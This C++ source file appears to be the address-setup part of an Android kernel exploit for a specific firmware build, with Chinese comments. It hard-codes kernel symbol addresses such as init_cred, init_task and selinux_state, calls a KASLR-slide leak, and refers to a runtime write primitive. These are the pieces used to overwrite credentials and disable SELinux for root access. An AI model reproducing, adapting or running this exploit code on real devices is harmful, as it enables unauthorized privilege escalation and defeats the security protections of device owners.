#include "const.h"
#include "tools.h"
#include "selinux/const.h"
#include "prim2/prim2.h"
static Print print("init_addrs");
void real_addr() {
    // XYAO-W00 104.2.0.248 镜像 vmlinux-to-elf 恢复的 kallsyms（工作假设：与 4.2.0.251 同布局）
    LINK_DATA_START  = 0xffffffc012f63000UL;
    LINK_DATA_END    = 0xffffffc013af0000UL;   // _end
    LINK_BSS_START   = 0xffffffc013586008UL;   // __bss_start
    LINK_BSS_STOP    = 0xffffffc013ae33e0UL;   // __bss_stop
    LINK_INIT_TASK   = 0xffffffc0134f3180UL;
    LINK_INIT_CRED   = 0xffffffc0133a7c18UL;
    LINK_TCPMEM_DATA = 0xffffffc0134ab538UL;   // ipv4_table[4].data
    LINK_SYSCTL_TCP_MEM = 0xffffffc012f96678UL; // sysctl_tcp_mem
    LINK_SELINUX_STATE = 0xffffffc013731c68UL; // selinux_state
    LINK_LOCK_START = LINK_BSS_START;
    LINK_TEXTOFF = 0;
    WAITER_IDX = 54;
    STORE_PATH = "/data/local/tmp/erblk";
    print("已载入 XYAO-W00 104.2.0.248 地址");
}

void init_addrs() {
    //改成真机地址
    if (getenv("REAL")) {
        real_addr();
    }
    //选槽
    if (auto sl = getenv("SLOT")) {
        SLOT = std::stoul(sl);
    }
    else print("没有给定SLOT，默认=0");

    //泄露KASLR偏移
    if (auto s = getenv("SLIDE")) {
        slide = std::stoul(s, nullptr, 16);
        print("用户给定slide=",s," 跳过KASLR偏移泄露");
    } else leak_slide();

    //VICTIM PAYLOAD LOCK WAITER及其布局由写原语方法运行时设置
    if (auto sa = getenv("SHIFT_ALL")) {
        unsigned long d = std::stoul(sa, nullptr, 16);
        LINK_DATA_START += d; LINK_DATA_END += d; LINK_BSS_START += d; LINK_BSS_STOP += d;
        LINK_INIT_TASK += d; LINK_LOCK_START += d; LINK_TCPMEM_DATA += d; LINK_SYSCTL_TCP_MEM += d;
        LINK_INIT_CRED += d; LINK_SELINUX_STATE += d; LINK_INIT_THREAD_UNION += d;
        LINK_UserReserveKbytes_DATA += d; LINK_AdminReserveKbytes_DATA += d;
        print("SHIFT_ALL: all LINK_* +=", ultohex(d, true));
    }
    if (auto sd = getenv("SHIFT_TCPMEM")) {
        LINK_TCPMEM_DATA += std::stoul(sd, nullptr, 16);
        print("SHIFT_TCPMEM: LINK_TCPMEM_DATA=", ultohex(LINK_TCPMEM_DATA, true));
    }
    INIT_TASK = LINK_INIT_TASK + slide;    // &init_task

    static_assert(std::atomic<int>::is_always_lock_free);
    static_assert(std::atomic<bool>::is_always_lock_free);
    static_assert(std::atomic<unsigned long>::is_always_lock_free);
}
